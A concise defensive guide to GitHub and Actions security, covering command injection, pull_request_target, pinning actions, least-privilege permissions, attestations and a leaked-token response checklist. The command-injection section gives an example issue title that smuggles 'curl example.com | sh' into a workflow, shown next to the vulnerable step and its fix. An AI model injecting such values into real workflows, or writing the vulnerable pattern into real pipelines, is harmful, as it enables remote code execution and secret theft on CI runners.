# GitHub security

## Threats and controls

| Threat | Main control |
|---|---|
| Stolen account | Passkey or security key |
| Leaked token | Minimum scope, expiry, push protection |
| Command injection | Pass data through environment variables |
| Malicious code from a fork | `pull_request`, without secrets |
| Compromised action | Pinned to a commit, few actions |
| Malicious dependency | Lockfile, waiting period, review |
| Cache poisoning | Do not use cache in release workflows |

## Command injection

GitHub replaces `${{ }}` **before** the shell sees the script. If the title of an issue is `"; curl example.com | sh; "`, this runs it:

```yaml
steps:
  - run: echo "${{ github.event.issue.title }}"  # vulnerable
```

As a variable, it is only data:

```yaml
steps:
  - run: echo "$TITLE"
    env:
      TITLE: ${{ github.event.issue.title }}
```

Titles, texts, comments, branch names and emails are untrusted.

## pull_request_target

It has secrets and write permission, on events caused by strangers. It is safe to label or comment. It becomes dangerous when it downloads and runs the fork's code, including `npm install` or `make`.

To publish the results of a fork: run the code in `pull_request` without privileges, save the result as an artifact, and read it as **data** from a separate workflow.

## Third-party actions

An action runs with access to the job: files, token and secrets.

```bash
gh api repos/actions/checkout/commits/v7.0.1 --jq .sha
```

```yaml
steps:
  - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

Pinning does not protect from what that version already contains, nor from what it downloads. Use few, review them, and let Dependabot propose updates. If one line of shell does the same, use it.

## Minimum permissions

```yaml
permissions: {}
jobs:
  test:
    permissions:
      contents: read
    runs-on: ubuntu-24.04
    steps:
      - run: make test
  release:
    needs: test
    permissions:
      contents: write
    runs-on: ubuntu-24.04
    steps:
      - run: ./release.sh
```

Separate the job that builds from the one that publishes: the code of your dependencies runs in the first one.

## Provenance

An attestation proves in which repository, commit and workflow a file was built:

```bash
gh attestation verify app.tar.gz --repo OWNER/REPO
```

It only protects if someone verifies it before deploying. In private repositories, its availability depends on your plan.

## Settings to enable

- [ ] Secret scanning and push protection
- [ ] Dependabot alerts and security updates
- [ ] Private vulnerability reporting
- [ ] Read-only default token for Actions
- [ ] Approval for workflows from external contributors
- [ ] Rulesets for `main` and `v*`

## Incident: a token was leaked

1. **Revoke it.** Do not wait to know who used it.
2. Find out its scope, and everything it could read.
3. Review the activity: pushes, workflow runs, new keys, webhooks, members and applications.

```bash
gh api repos/OWNER/REPO/keys --jq '.[] | [.title, .created_at, .read_only]'
gh api repos/OWNER/REPO/hooks --jq '.[] | [.config.url, .created_at]'
gh run list --limit 50
```

4. Rotate **every** secret that was accessible to the workflows.
5. Compare releases and published packages with what they should contain.
6. [Clean the history](../03-git/security.md#remove-a-secret-from-history).
7. Write down the cause, and the control that would have prevented it.
